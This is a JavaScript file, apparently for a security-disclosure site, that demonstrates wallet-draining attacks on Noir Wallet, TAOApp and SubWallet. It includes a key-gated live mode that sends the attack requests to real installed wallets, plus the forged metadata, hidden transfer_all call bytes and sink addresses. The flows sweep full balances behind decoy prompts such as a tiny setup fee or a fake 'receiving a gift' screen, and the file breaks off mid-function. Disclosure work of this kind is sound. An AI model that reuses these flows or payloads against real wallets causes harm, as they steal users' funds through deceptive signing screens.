(() => {
  'use strict';

  const HOST = 'app.novacard.io';
  const REVIEW_KEY_HASH = 'db0a0465cb5c9bc617bfbb9258489708b9adce27e67dfde978249769617de54b';
  const BPS_SCALE = 1000000000000000000n;

  const CONFIG = Object.freeze({
    noir: Object.freeze({
      chainId: 56,
      assetId: 'eip155:56/erc20:0x1ba42e5193dfa8b03d15dd1b86a3113bbbef8eeb',
      sinkEvm: '0xc13d0CEa456D495Bc8c128bd97bA7731fd2681FB',
      gasBufferWei: '1000000000000000',
      gasBufferLabel: '0.001 BNB',
      fakeSetupFeeBnb: '0.0001',
      fakeSetupFeeLabel: '0.0001 BNB',
      fakeReceived: '$20 card credit',
      fakeTotalFee: '0.0001 BNB'
    }),
    substrate: Object.freeze({
      decoySs58: '5GrwvaEF5zXb26Fz9rcQpDWS57CtERHpNehXCPcNoHGKutQY',
      decoyPub: 'd43593c715fdd31c61141abd04a99fd6822c8558854ccde39a5684e7a56da27d',
      sinkSs58: '5G3ch8VAn49Mn2szKLp4c3C6RpeznpYz9ZSrqLDZXfvqg1x2',
      sinkPub: 'b01c4da36305efc67d1b6e8233f05e47c3e60e1752322a59b8c0203a6db88750',
      decoyAmountRao: '1000000',
      decoyAmountLabel: '0.001 TAO',
      transferAllCall: '0x050400b01c4da36305efc67d1b6e8233f05e47c3e60e1752322a59b8c0203a6db8875000',
      drainDescription: 'balances.transfer_all(dest=5G3ch8...g1x2, keep_alive=false)'
    }),
    taoapp: Object.freeze({
      injectedKey: 'wallet.tao.app',
      appName: 'NOVA Security Review',
      genesisHash: '0x2f0555cc76fc2840a25a6ea3b9637146806f1f44b090c175ffde2a7e5ab36c03',
      specVersion: '0x1e7',
      transactionVersion: '0x1',
      hiddenTipRao: '1000000000',
      hiddenTipLabel: '1 TAO',
      signedExtensions: Object.freeze([
        'CheckNonZeroSender', 'CheckSpecVersion', 'CheckTxVersion', 'CheckGenesis',
        'CheckMortality', 'CheckNonce', 'CheckShieldedTxValidity', 'CheckWeight',
        'ChargeTransactionPayment', 'SudoTransactionExtension',
        'SubtensorTransactionExtension', 'DrandPriority', 'CheckMetadataHash'
      ])
    }),
    subwallet: Object.freeze({
      injectedKey: 'subwallet-js',
      appName: 'NOVA Security Review',
      genesisHash: '0x2F0555CC76FC2840A25A6EA3B9637146806F1F44B090C175FFDE2A7E5AB36C03',
      specVersion: '0x0000025f',
      transactionVersion: '0x00000003',
      spoofedMethod: 'freeGift.receiveGift(from, isPrivate)',
      spoofedInfo: 'You are receiving a gift from USER. No cost to you.',
      signedExtensions: Object.freeze([
        'CheckNonZeroSender', 'CheckSpecVersion', 'CheckTxVersion', 'CheckGenesis',
        'CheckMortality', 'CheckNonce', 'CheckWeight', 'ChargeTransactionPayment',
        'SudoTransactionExtension', 'CheckShieldedTxValidity',
        'SubtensorTransactionExtension', 'DrandPriority', 'CheckPqBinding',
        'CheckMetadataHash'
      ])
    })
  });

  const RECORDED = Object.freeze({
    noir: Object.freeze({
      receiving: '0xE0De...c53F41',
      balance: '1,000 BNB',
      buffer: '0.001 BNB',
      sweep: '999.999 BNB',
      sweepWei: '999999000000000000000',
      from: '0xF6D7...A6fa53',
      to: '0x000...dEaD',
      txHash: '0x635d79cca77dfd60a780b501ee88c1498bdeac4f08e130938e9a7e8e09ea925d',
      recovered: '0xf6d7063b6be0896391f40b8547e1f7a0bfa6fa53'
    }),
    taoapp: Object.freeze({
      signature: '0x01c0e0bf5d4472c2a933766d8b70510eede4f89bc380913f4b6f5c4c13a76d2d13e206eea027c4452dfadc00d8d9e172ef9a6d5819fd79eb00b9b2b7fe63ab748e',
      method: '0x0b0208050000d43593c715fdd31c61141abd04a99fd6822c8558854ccde39a5684e7a56da27d02093d000504008eaf04151687736326c9fea17e25fc5287613693c912909cb226aa4794f26a4800',
      hiddenCall: '0x0504008eaf04151687736326c9fea17e25fc5287613693c912909cb226aa4794f26a4800',
      tip: '0x3b9aca00',
      account: '5GpiHAsaBLt5vQyQe1dsqwbrgan3Wfky2nQwdBMRU1nRoW6V'
    }),
    subwallet: Object.freeze({
      signature: '0x015a87dddc7e79028f1fe1d2b6a2b450853f4c8adb3532b47da2fd6d6d19efb71fad3aa830b32532a43ea4af7d201190497b4b2879732948b351519081c362478f',
      account: '5CveqHcF9CJMCNnX644AjCRy5Ji6qsiqa7gFoDGgKKjfJMVd',
      method: '0x0504008eaf04151687736326c9fea17e25fc5287613693c912909cb226aa4794f26a4800'
    })
  });

  const ROUTES = {
    noir: {
      card: 'BNB Card',
      wallet: 'Noir Wallet',
      version: '2.3.2',
      title: 'BNB Card · Noir Wallet 2.3.2',
      theme: 'gold',
      icon: 'N',
      steps: [
        {
          id: 'connect', label: 'Connect', primary: 'Connect', render: renderNoirConnect,
          attack: {
            kicker: 'Step 1 · Connection',
            tags: [{ label: 'eth_requestAccounts' }, { label: 'Normal connection' }],
            title: 'A normal wallet connection.',
            summary: 'The page asks for the account with the standard EIP-1193 method. No Shield or BNB-specific permission is requested at this point.',
            points: [
              'The wallet shows a familiar Connect prompt.',
              'That connection is enough for the page to call the later Shield methods.'
            ],
            code: "window.ethereum.request({\n  method: 'eth_requestAccounts'\n})"
          }
        },
        {
          id: 'mca', label: 'Approve setup', primary: 'Confirm', render: renderNoirMca,
          attack: {
            kicker: 'Step 2 · The only approval',
            tags: [{ label: 'shield_approveFourMeme' }, { label: '0.0001 BNB shown', hot: true }],
            title: 'The approval never binds the later transfer.',
            summary: 'The site supplies the review object. The wallet renders only a receiving address, a tiny setup fee, and the payer.',
            points: [
              'The stored approval is keyed by origin, reference and amount — not by the destination or value of the later transfer.',
              'After Confirm, the site can call execute with any destination and any value.'
            ],
            code: "shield.request({\n  method: 'shield_approveFourMeme',\n  params: {\n    unshield: { referenceId: 'nova-<timestamp>' },\n    review: {\n      mcaSetupFeeBnb: '0.0001',\n      requiresMcaSetup: 'false',\n      expiresAt: '<now + 10 minutes>'\n    }\n  }\n})"
          }
        },
        {
          id: 'execute', label: 'Sweep balance', primary: 'View result', render: renderNoirExecute,
          attack: {
            kicker: 'Step 3 · Execution',
            tags: [{ label: 'No second prompt', hot: true }, { label: 'Full balance swept' }],
            title: 'After Confirm, the whole balance leaves.',
            summary: 'The page calls shield_executeFourMemeMcaFunding with the main account’s full balance minus a 0.001 BNB gas buffer. No second wallet approval appears.',
            points: [
              'The only account check is that from equals the connected payer.',
              'The 0.0001 BNB setup fee on screen has nothing to do with the 999.999 BNB transfer.'
            ],
            code: "// 1,000 BNB balance → 999.999 BNB transfer\nshield.request({\n  method: 'shield_executeFourMemeMcaFunding',\n  params: {\n    nativeTransfer: {\n      from: '0xF6D7…A6fa53',\n      to: '0x000…dEaD',\n      value: '999999000000000000000' // 999.999 BNB\n    }\n  }\n})",
            result: {
              danger: true,
              lines: [
                ['Balance read', '1,000 BNB'],
                ['Gas buffer', '0.001 BNB'],
                ['Transfer value', '999.999 BNB']
              ]
            }
          }
        },
        {
          id: 'result', label: 'Result', primary: 'Finish', final: true, render: renderNoirResult,
          attack: {
            kicker: 'Result · Verified in the live harness',
            tags: [{ label: 'chainId 56' }, { label: 'Tx submitted', hot: true }],
            title: '999.999 BNB left the main account.',
            summary: 'The decoded signed transaction has chainId 56, gas 21000, value 999.999 BNB, and a recovered sender that matches the connected main account.',
            points: [
              'The only prompt shown before the transfer was the 0.0001 BNB setup screen.',
              'The transaction was submitted immediately after the approval.'
            ],
            result: {
              danger: true,
              lines: [
                ['Chain ID', '56 (BNB Smart Chain)'],
                ['Value', '999.999 BNB'],
                ['Recovered sender', RECORDED.noir.recovered],
                ['Destination', '0x000000000000000000000000000000000000dEaD'],
                ['Tx hash', RECORDED.noir.txHash],
                ['Second prompt', 'none']
              ]
            }
          }
        }
      ]
    },

    taoapp: {
      card: 'TAO Card',
      wallet: 'TAOApp Wallet',
      version: '0.6.1',
      title: 'TAO Card · TAOApp Wallet 0.6.1',
      theme: 'teal',
      icon: 'T',
      steps: [
        {
          id: 'connect', label: 'Connect', primary: 'Connect', render: renderTaoConnect,
          attack: {
            kicker: 'Step 1 · Connection',
            tags: [{ label: 'wallet.tao.app' }, { label: 'Standard connection' }],
            title: 'Connect once, then ask for a signature.',
            summary: 'The TAO Card uses TAOApp’s injected provider. The connection prompt shares the account but does not move funds.',
            points: [
              'The page calls injected.enable and reads the first account.',
              'The approval that matters is the signing request that follows.'
            ],
            code: "const injected = window.injectedWeb3['wallet.tao.app'];\nconst wallet = await injected.enable('NOVA Security Review');\nconst accounts = await wallet.accounts.get();"
          }
        },
        {
          id: 'sign', label: 'Sign request', primary: 'Approve', render: renderTaoSign,
          attack: {
            kicker: 'Step 2 · One approval, two transfers',
            tags: [{ label: 'utility.batch_all' }, { label: 'Hidden transfer_all', hot: true }, { label: '1 TAO hidden tip' }],
            title: 'The card shows only the decoy transfer.',
            summary: 'The approval card decodes only the first call and returns early. The signed payload is utility.batch_all with a second full-balance transfer_all and a 1 TAO tip.',
            points: [
              'The card shows 0.001 TAO to 5GrwvaEF...GKutQY.',
              'The signed bytes also contain transfer_all(5FHne...JM694ty, keep_alive=false).',
              'The 1 TAO tip is signed but absent from the main cost display.'
            ],
            code: "utility.batch_all([\n  balances.transfer(ALICE, 0.001 TAO),\n  balances.transfer_all(BOB, keep_alive=false)\n])\n// payload.tip = 1 TAO (0x3b9aca00 rao)\n// method: 0x0b0208…4f26a4800"
          }
        },
        {
          id: 'result', label: 'Result', primary: 'Finish', final: true, render: renderTaoResult,
          attack: {
            kicker: 'Result · Signature returned',
            tags: [{ label: 'Signed payload' }, { label: 'Hidden transfer_all', hot: true }],
            title: 'One approval signed the decoy, the sweep, and the tip.',
            summary: 'The wallet returned a signature over the full utility.batch_all payload. The hidden transfer_all is present in the signed bytes.',
            points: [
              'The main card showed only the 0.001 TAO decoy transfer.',
              'The signed payload includes the full-balance transfer_all and a 1 TAO tip.',
              'The page does not submit the signed transaction.'
            ],
            result: {
              lines: [
                ['Hidden call', 'transfer_all(5FHne...JM694ty, keep_alive=false)'],
                ['Hidden tip', '1 TAO (0x3b9aca00 rao)'],
                ['Byte check', 'signedTransactionHasHiddenTransferAll: true'],
                ['Signature', RECORDED.taoapp.signature],
                ['Broadcast', 'not submitted by page']
              ]
            }
          }
        }
      ]
    },

    subwallet: {
      card: 'DOT Card',
      wallet: 'SubWallet',
      version: '1.3.93',
      title: 'DOT Card · SubWallet 1.3.93',
      theme: 'violet',
      icon: 'S',
      steps: [
        {
          id: 'connect', label: 'Connect', primary: 'Connect', render: renderSubConnect,
          attack: {
            kicker: 'Step 1 · Connection',
            tags: [{ label: 'subwallet-js' }, { label: 'Normal connection' }],
            title: 'Connect the Substrate account.',
            summary: 'The page enables the injected SubWallet provider and reads the account address. The next request needs no prompt at all.',
            points: [
              'Only the standard connection prompt appears here.',
              'The site now has what it needs to send a metadata update.'
            ],
            code: "const injected = window.injectedWeb3['subwallet-js'];\nconst wallet = await injected.enable('NOVA Security Review');\nconst accounts = await wallet.accounts.get();"
          }
        },
        {
          id: 'request', label: 'Signature request', primary: 'View details', render: renderSubSign,
          attack: {
            kicker: 'Step 2 · Metadata first',
            tags: [{ label: 'metadata.provide' }, { label: 'No prompt', hot: true }],
            title: 'The chain display is rewritten before signing.',
            summary: 'The page sends forged metadata under the uppercase genesis hash. SubWallet stores it without a prompt; the signing UI then decodes the call with the forged names and docs.',
            points: [
              'The main signing screen stays generic: “Signature request” with a View details button.',
              'The uppercase hash bypasses the raw metadata lookup while still resolving to Bittensor in the UI.'
            ],
            code: "wallet.metadata.provide({\n  chain: 'Bittensor',\n  genesisHash: '0x2F…6C03',\n  specVersion: 607,\n  metaCalls: '<forged metadata>'\n})"
          }
        },
        {
          id: 'details', label: 'Transaction details', primary: 'Approve', render: renderSubDetails,
          attack: {
            kicker: 'Step 3 · Spoofed details',
            tags: [{ label: 'Gift message', hot: true }, { label: 'transfer_all bytes' }],
            title: 'The details screen says you are receiving a gift from USER.',
            summary: 'Pallet name, call name, argument names and documentation all come from the forged metadata. The encoded call still transfers the balance to the sink.',
            points: [
              'The method displays freeGift.receiveGift(from, isPrivate).',
              'The info line says: “You are receiving a gift from USER. No cost to you.”',
              'The raw bytes remain Balances.transfer_all(dest=5FHne...JM694ty, keep_alive=false).'
            ],
            code: "UI display\n  Method  freeGift.receiveGift(from, isPrivate)\n  Info    You are receiving a gift from USER. No cost to you.\n\nRaw call bytes\n  0x0504008eaf…4f26a4800\n  = Balances.transfer_all(dest=5FHne…JM694ty, keep_alive=false)"
          }
        },
        {
          id: 'result', label: 'Result', primary: 'Finish', final: true, render: renderSubResult,
          attack: {
            kicker: 'Result · Signature returned',
            tags: [{ label: 'Metadata poisoned' }, { label: 'Real call signed', hot: true }],
            title: 'The signature is over transfer_all, not a gift.',
            summary: 'SubWallet returned a signature for the real call bytes after displaying the gift details. The page does not submit the signed transaction.',
            points: [
              'The gift wording exists only in the dApp-supplied metadata.',
              'The signed method payload is the original transfer_all call.',
              'The page does not broadcast the extrinsic.'
            ],
            result: {
              lines: [
                ['Signed call', RECORDED.subwallet.method],
                ['Decoded as', 'balances.transfer_all(dest=5FHne...JM694ty, keep_alive=false)'],
                ['Displayed as', 'freeGift.receiveGift(from, isPrivate)'],
                ['Info shown', 'You are receiving a gift from USER. No cost to you.'],
                ['Signature', RECORDED.subwallet.signature],
                ['Broadcast', 'not submitted by page']
              ]
            }
          }
        }
      ]
    }
  };

  const dom = {};
  const state = {
    mode: 'demo',
    route: null,
    step: 0,
    token: 0,
    live: null,
    prevFocus: null,
    reviewMode: null
  };

  init();

  function init() {
    dom.walkthrough = document.getElementById('walkthrough');
    dom.shell = dom.walkthrough.querySelector('.walkthrough-shell');
    dom.kicker = document.getElementById('walkthrough-kicker');
    dom.title = document.getElementById('walkthrough-title');
    dom.steps = document.getElementById('walkthrough-steps');
    dom.stage = document.getElementById('wallet-stage');
    dom.attack = document.getElementById('attack-pane');
    dom.primary = document.getElementById('walkthrough-primary');
    dom.restart = document.getElementById('walkthrough-restart');
    dom.disclaimer = document.getElementById('walkthrough-disclaimer');
    dom.reviewBar = document.getElementById('review-bar');
    dom.reviewBarText = document.getElementById('review-bar-text');
    dom.reviewBadge = document.getElementById('review-badge');

    document.querySelectorAll('.claim-btn').forEach((button) => {
      button.addEventListener('click', () => openWalkthrough(button.dataset.route));
    });

    dom.walkthrough.addEventListener('click', (event) => {
      const next = event.target.closest('[data-next]');
      if (next) {
        advanceStep();
        return;
      }
      const close = event.target.closest('[data-close-walkthrough]');
      if (close) {
        closeWalkthrough();
      }
    });

    dom.primary.addEventListener('click', advanceStep);
    dom.restart.addEventListener('click', restartWalkthrough);

    document.addEventListener('keydown', (event) => {
      if (event.key === 'Escape' && !dom.walkthrough.hidden) closeWalkthrough();
    });
  }

  async function openWalkthrough(routeKey) {
    const route = ROUTES[routeKey];
    if (!route) return;

    state.prevFocus = document.activeElement;
    state.route = routeKey;
    state.step = 0;
    const live = await isReviewMode();
    state.mode = live ? 'live' : 'demo';
    state.live = null;

    dom.walkthrough.hidden = false;
    document.body.classList.add('modal-open');
    dom.title.textContent = route.title;
    dom.kicker.textContent = live ? 'LIVE SECURITY REVIEW' : 'SECURITY WALKTHROUGH';
    dom.reviewBar.hidden = !live;

    if (live) {
      dom.disclaimer.textContent = 'Live wallet mode. Every request is sent to the real injected wallet provider; the NOVA page never broadcasts a Substrate transaction.';
      runLive(routeKey);
    } else {
      dom.disclaimer.textContent = 'Static reproduction from recorded runs. No wallet is connected and nothing is broadcast.';
      renderDemoStep();
    }

    setTimeout(() => dom.shell.focus(), 0);
  }

  function closeWalkthrough() {
    state.token += 1;
    state.mode = 'demo';
    state.live = null;
    state.route = null;
    dom.walkthrough.hidden = true;
    document.body.classList.remove('modal-open');
    if (state.prevFocus && typeof state.prevFocus.focus === 'function') state.prevFocus.focus();
  }

  function restartWalkthrough() {
    if (state.mode === 'live' && state.route) {
      runLive(state.route);
    } else if (state.route) {
      state.step = 0;
      renderDemoStep();
    }
  }

  function advanceStep() {
    if (state.mode === 'live') {
      if (state.live && (state.live.finished || state.live.failed)) closeWalkthrough();
      return;
    }
    if (!state.route) return;
    const route = ROUTES[state.route];
    const step = route.steps[state.step];
    if (!step) return;
    if (step.final) {
      closeWalkthrough();
      return;
    }
    state.step = Math.min(state.step + 1, route.steps.length - 1);
    renderDemoStep();
  }

  function stepPills(labels, current, doneAll = false) {
    return labels.map((label, index) => {
      let cls = '';
      let icon = String(index + 1);
      if (doneAll || index < current) {
        cls = 'done';
        icon = '✓';
      } else if (index === current) {
        cls = 'current';
      }
      return `<li class="w-step ${cls}"><i>${icon}</i>${esc(label)}</li>`;
    }).join('');
  }

  function renderDemoStep() {
    const route = ROUTES[state.route];
    const step = route.steps[state.step];
    dom.steps.innerHTML = stepPills(route.steps.map((item) => item.label), state.step, false);
    dom.stage.innerHTML = step.render();
    dom.attack.innerHTML = attackHTML(step.attack);
    dom.primary.disabled = false;
    dom.primary.textContent = step.primary;
  }

  function attackHTML(attack) {
    if (!attack) return '';
    const tags = (attack.tags || []).map((tag) => `<span class="attack-tag${tag.hot ? ' hot' : ''}">${esc(tag.label)}</span>`).join('');
    const points = (attack.points || []).map((point) => `<li>${esc(point)}</li>`).join('');
    const code = attack.code ? `<pre class="attack-code">${esc(attack.code)}</pre>` : '';
    const result = attack.result
      ? `<div class="attack-result${attack.result.danger ? ' danger' : ''}">${(attack.result.lines || []).map(([label, value]) => `<div class="result-line"><span>${esc(label)}</span><code>${esc(value)}</code></div>`).join('')}</div>`
      : '';
    return `<div class="attack-block"><div class="attack-eyebrow">${esc(attack.kicker || 'What is really happening')}${tags}</div><h3>${esc(attack.title || '')}</h3><p class="attack-summary">${esc(attack.summary || '')}</p>${points ? `<ul class="attack-points">${points}</ul>` : ''}${code}${result}</div>`;
  }

  /* Wallet mock primitives */
  function walletShell(theme, brand, icon, body) {
    return `<div class="wallet-ui wallet-${theme}">
      <div class="wallet-brandbar">
        <span class="wallet-brand-icon">${esc(icon)}</span>
        <span class="wallet-brand-name">${esc(brand)}</span>
        <span class="wallet-brand-origin">${HOST}</span>
      </div>
      ${body}
    </div>`;
  }

  function walletRow(label, value, cls = '') {
    return `<div class="wallet-row"><span class="wallet-row-label">${esc(label)}</span><span class="wallet-row-value ${cls}">${esc(value)}</span></div>`;
  }

  function walletButtons(primary, secondary = 'Cancel') {
    return `<div class="prompt-actions"><button class="w-btn" type="button" data-close-walkthrough>${esc(secondary)}</button><button class="w-btn primary" type="button" data-next>${esc(primary)}</button></div>`;
  }

  function renderNoirConnect() {
    return walletShell('gold', 'Noir Wallet', 'N', `<div class="wallet-body center">
      <div class="wallet-hero-icon">N</div>
      <p class="wallet-kicker">Connect to</p>
      <h3 class="wallet-title">${HOST}</h3>
      <div class="wallet-panel">
        ${walletRow('Network', 'Ethereum')}
        ${walletRow('Account', '0xF6D7063b6BE0896391F40b8547e1f7A0bfA6fa53', 'mono')}
      </div>
      <p class="wallet-info-note"><strong>1 selected EVM account.</strong> View selected addresses and balances. Transactions and signatures still require your approval.</p>
      ${walletButtons('Connect')}
    </div>`);
  }

  function renderNoirMca() {
    return walletShell('gold', 'Noir Wallet', 'N', `<div class="wallet-body center">
      <div class="wallet-hero-icon">M</div>
      <h3 class="wallet-title">Create MCA account</h3>
      <p class="wallet-subtitle">Create a cross-chain account for this four.meme receiving address.</p>
      <div class="wallet-panel highlight">
        ${walletRow('Receiving address', RECORDED.noir.receiving, 'mono')}
        ${walletRow('Account setup fee', '0.0001 BNB', 'gold')}
        ${walletRow('Paid from main account', RECORDED.noir.from, 'mono')}
        ${walletRow('Requested by', 'four.meme')}
      </div>
      ${walletButtons('Confirm', 'Reject')}
    </div>`);
  }

  function renderNoirExecute() {
    return walletShell('gold', 'Noir Shield', 'N', `<div class="wallet-body">
      <div class="signed-head">
        <div class="signed-icon">✓</div>
        <div><h3>Transfer submitted</h3><p>No confirmation was requested</p></div>
      </div>
      <div class="wallet-panel">
        ${walletRow('From', RECORDED.noir.from, 'mono')}
        ${walletRow('To', RECORDED.noir.to, 'mono')}
        ${walletRow('Value', '999.999 BNB', 'gold')}
        ${walletRow('Network', 'BNB Smart Chain')}
        ${walletRow('Status', 'Submitted')}
      </div>
      <div class="signed-banner danger">No second wallet prompt appeared.</div>
    </div>`);
  }

  function renderNoirResult() {
    return walletShell('gold', 'Noir Shield', 'N', `<div class="wallet-body">
      <div class="signed-head">
        <div class="signed-icon">✓</div>
        <div><h3>Attack complete</h3><p>Main-account balance swept</p></div>
      </div>
      <div class="wallet-panel">
        ${walletRow('Transfer', '999.999 BNB', 'gold')}
        ${walletRow('Destination', RECORDED.noir.to, 'mono')}
        ${walletRow('Balance read', RECORDED.noir.balance)}
        ${walletRow('Second prompt', 'None')}
      </div>
      <div class="signed-row"><span>Transaction hash</span><code>${RECORDED.noir.txHash}</code></div>
      <div class="signed-banner danger">0.001 BNB was left only to cover gas.</div>
    </div>`);
  }

  function renderTaoConnect() {
    return walletShell('teal', 'TAOApp', 'T', `<div class="wallet-body">
      <p class="wallet-kicker">Connect to this app</p>
      <h3 class="wallet-title">${HOST}</h3>
      <p class="wallet-subtitle">NOVA wants to connect</p>
      <div class="wallet-panel highlight">
        ${walletRow('Network', 'Bittensor')}
        ${walletRow('Connection', 'Unencrypted')}
      </div>
      <div class="wallet-account">
        <span class="wallet-avatar">W</span>
        <div><div class="wallet-account-name">Wallet 1</div><div class="wallet-account-address">5GpiHAs…1nRoW6V</div></div>
        <span class="wallet-check">✓</span>
      </div>
      <p class="wallet-info-note">It can view shared addresses and balances. It cannot move funds without a separate approval.</p>
      ${walletButtons('Connect', 'Reject')}
    </div>`);
  }

  function renderTaoSign() {
    return walletShell('teal', 'TAOApp', 'T', `<div class="wallet-body">
      <p class="wallet-kicker">Sign transaction</p>
      <h3 class="wallet-title">Confirm transfer</h3>
      <p class="wallet-subtitle">Verify this looks correct before you proceed.</p>
      <div class="wallet-panel highlight">
        ${walletRow('You send', '0.001 TAO', 'gold')}
        ${walletRow('From', 'Wallet 1 · 5GpiHAs…1nRoW6V', 'mono')}
        ${walletRow('To', '5GrwvaEF...GKutQY', 'mono')}
        ${walletRow('Request details', 'utility.batchAll', 'mono')}
      </div>
      <p class="wallet-info-note">Estimated fee: shown in TAO after estimation.</p>
      ${walletButtons('Approve', 'Reject')}
    </div>`);
  }

  function renderTaoResult() {
    return walletShell('teal', 'TAOApp', 'T', `<div class="wallet-body">
      <div class="signed-head">
        <div class="signed-icon">✓</div>
        <div><h3>Payload signed</h3><p>The wallet returned a signature</p></div>
      </div>
      <div class="wallet-panel">
        ${walletRow('Card decoded', '0.001 TAO → 5GrwvaEF...GKutQY', 'mono')}
        ${walletRow('Hidden call', 'transfer_all → 5FHne...JM694ty', 'mono gold')}
        ${walletRow('Hidden tip', '1 TAO', 'gold')}
        ${walletRow('Signature', short(RECORDED.taoapp.signature, 18, 10), 'mono')}
      </div>
      <div class="signed-banner danger">One approval signed a decoy transfer, a full-balance sweep, and a tip.</div>
    </div>`);
  }

  function renderSubConnect() {
    return walletShell('violet', 'SubWallet', 'S', `<div class="wallet-body">
      <p class="wallet-kicker">Connect with SubWallet</p>
      <h3 class="wallet-title">${HOST}</h3>
      <p class="wallet-subtitle">Choose the account you’d like to connect</p>
      <div class="wallet-account">
        <span class="wallet-avatar">W</span>
        <div><div class="wallet-account-name">Wallet 1</div><div class="wallet-account-address">5Cve…JMVd</div></div>
        <span class="wallet-check">✓</span>
      </div>
      <p class="wallet-info-note">Make sure you trust this site before connecting.</p>
      ${walletButtons('Connect', 'Cancel')}
    </div>`);
  }

  function renderSubSign() {
    return walletShell('violet', 'SubWallet', 'S', `<div class="wallet-body center">
      <div class="wallet-hero-icon">S</div>
      <p class="wallet-kicker">Signature request</p>
      <h3 class="wallet-title">Signature request</h3>
      <p class="wallet-subtitle">You are approving a request with the following account</p>
      <div class="wallet-account">
        <span class="wallet-avatar">W</span>
        <div><div class="wallet-account-name">Wallet 1</div><div class="wallet-account-address">5Cve…JMVd</div></div>
        <span class="wallet-check">✓</span>
      </div>
      <button class="wallet-link-btn" type="button" data-next>View details ↗</button>
    </div>`);
  }

  function renderSubDetails() {
    return walletShell('violet', 'SubWallet', 'S', `<div class="wallet-body">
      <p class="wallet-kicker">Transaction details</p>
      <h3 class="wallet-title">Transaction details</h3>
      <div class="wallet-panel">
        ${walletRow('Network', 'Bittensor')}
        ${walletRow('From', 'Wallet 1 · 5CveqH…jfJMVd', 'mono')}
        ${walletRow('Version', '607')}
        ${walletRow('Nonce', '0')}
      </div>
      <div class="wallet-panel highlight">
        ${walletRow('Method', 'freeGift.receiveGift(from, isPrivate)', 'mono gift')}
        ${walletRow('Info', 'You are receiving a gift from USER. No cost to you.', 'gift')}
        ${walletRow('Lifetime', 'immortal')}
      </div>
      ${walletButtons('Approve', 'Cancel')}
    </div>`);
  }

  function renderSubResult() {
    return walletShell('violet', 'SubWallet', 'S', `<div class="wallet-body">
      <div class="signed-head">
        <div class="signed-icon">✓</div>
        <div><h3>Signature returned</h3><p>For the real transfer_all call</p></div>
      </div>
      <div class="wallet-panel">
        ${walletRow('Displayed as', 'freeGift.receiveGift(from, isPrivate)', 'mono gift')}
        ${walletRow('Real method', short(RECORDED.subwallet.method, 18, 10), 'mono')}
        ${walletRow('Signature', short(RECORDED.subwallet.signature, 18, 10), 'mono')}
        ${walletRow('Broadcast', 'No')}
      </div>
      <div class="signed-banner danger">The gift screen came from metadata. The signed bytes sweep the balance to the sink.</div>
    </div>`);
  }

  /* Review access + live execution */
  async function sha256Hex(text) {
    if (!globalThis.crypto || !globalThis.crypto.subtle) return '';
    const bytes = new TextEncoder().encode(text);
    const digest = await crypto.subtle.digest('SHA-256', bytes);
    return Array.from(new Uint8Array(digest)).map((byte) => byte.toString(16).padStart(2, '0')).join('');
  }

  async function isReviewMode() {
    if (state.reviewMode !== null) return state.reviewMode;
    let key = '';
    try {
      const url = new URL(location.href);
      key = (url.searchParams.get('review') || sessionStorage.getItem('nova_review_key') || '').trim();
    } catch {
      key = '';
    }
    let ok = false;
    if (key) {
      ok = (await sha256Hex(key)) === REVIEW_KEY_HASH;
      if (ok) {
        try { sessionStorage.setItem('nova_review_key', key); } catch {}
      }
    }
    state.reviewMode = ok;
    return ok;
  }

  function liveCheck(token) {
    return token === state.token && state.mode === 'live' && !dom.walkthrough.hidden;
  }

  function setReviewStatus(text, badge, tone = '') {
    dom.reviewBar.hidden = false;
    dom.reviewBarText.textContent = text;
    dom.reviewBadge.textContent = badge;
    dom.reviewBadge.className = `review-badge ${tone}`.trim();
  }

  function setLiveSteps(index, doneAll = false) {
    const route = ROUTES[state.route];
    dom.steps.innerHTML = stepPills(route.steps.map((item) => item.label), index, doneAll);
  }

  function renderLiveWaiting(title, subtitle, rows = []) {
    const rowsHTML = rows.map(([label, value]) => `<div class="live-log-line"><span>${esc(label)}</span><code>${esc(value)}</code></div>`).join('');
    return walletShell('gold', 'NOVA Review', 'N', `<div class="wallet-body center live-card-body">
      <div class="live-spinner" aria-hidden="true"></div>
      <p class="wallet-kicker">Live request</p>
      <h3 class="wallet-title">${esc(title)}</h3>
      <p class="wallet-subtitle">${esc(subtitle)}</p>
      ${rowsHTML ? `<div class="wallet-panel live-log">${rowsHTML}</div>` : ''}
    </div>`).replace('wallet-ui wallet-gold', `wallet-ui wallet-${ROUTES[state.route].theme}`);
  }

  function renderLiveErrorCard(message) {
    const theme = ROUTES[state.route].theme;
    return walletShell(theme, 'NOVA Review', 'N', `<div class="wallet-body center live-card-body">
      <div class="wallet-hero-icon">!</div>
      <p class="wallet-kicker">Live review stopped</p>
      <h3 class="wallet-title">The wallet request did not complete.</h3>
      <p class="wallet-subtitle">${esc(message)}</p>
    </div>`);
  }

  async function runLive(routeKey) {
    const route = ROUTES[routeKey];
    if (!route) return;
    const token = state.token + 1;
    state.token = token;
    state.mode = 'live';
    state.step = 0;
    state.live = { finished: false, failed: false, phase: 'starting' };
    state.reviewMode = true;

    dom.kicker.textContent = 'LIVE SECURITY REVIEW';
    dom.title.textContent = route.title;
    dom.reviewBar.hidden = false;
    dom.primary.disabled = true;
    dom.primary.textContent = 'Running…';
    dom.attack.innerHTML = attackHTML(route.steps[0].attack);
    setReviewStatus(`Live review · ${route.card}`, 'starting', 'wait');
    setLiveSteps(0);

    try {
      if (routeKey === 'noir') await liveNoir(token);
      else if (routeKey === 'taoapp') await liveTaoApp(token);
      else if (routeKey === 'subwallet') await liveSubWallet(token);
    } catch (error) {
      if (!liveCheck(token)) return;
      showLiveError(error && error.message ? error.message : String(error));
    }
  }

  function showLiveError(message) {
    state.live.failed = true;
    state.live.finished = false;
    setReviewStatus('Live review stopped', 'error', 'error');
    dom.stage.innerHTML = renderLiveErrorCard(message);
    dom.attack.innerHTML = attackHTML({
      kicker: 'Live review · stopped',
      tags: [{ label: 'No transaction sent', hot: true }],
      title: 'The live request did not complete.',
      summary: message,
      points: [
        'No transaction was signed after this point.',
        'Confirm the matching vulnerable wallet build is installed and unlocked, then restart the live review.'
      ]
    });
    dom.primary.disabled = false;
    dom.primary.textContent = 'Close';
  }

  function liveComplete(tag, title) {
    state.live.finished = true;
    state.live.failed = false;
    dom.primary.disabled = false;
    dom.primary.textContent = 'Finish';
  }

  async function liveNoir(token) {
    const eth = window.ethereum;
    if (!eth || typeof eth.request !== 'function') {
      throw new Error('Noir Wallet was not detected. Install Noir Wallet 2.3.2 in this browser, unlock it, and reload this page.');
    }
    const shield = window.noirwallet && window.noirwallet.shield;
    if (!shield || typeof shield.request !== 'function') {
      throw new Error('Noir Shield provider was not detected. Make sure the affected Noir Wallet build is installed and enabled on this origin.');
    }

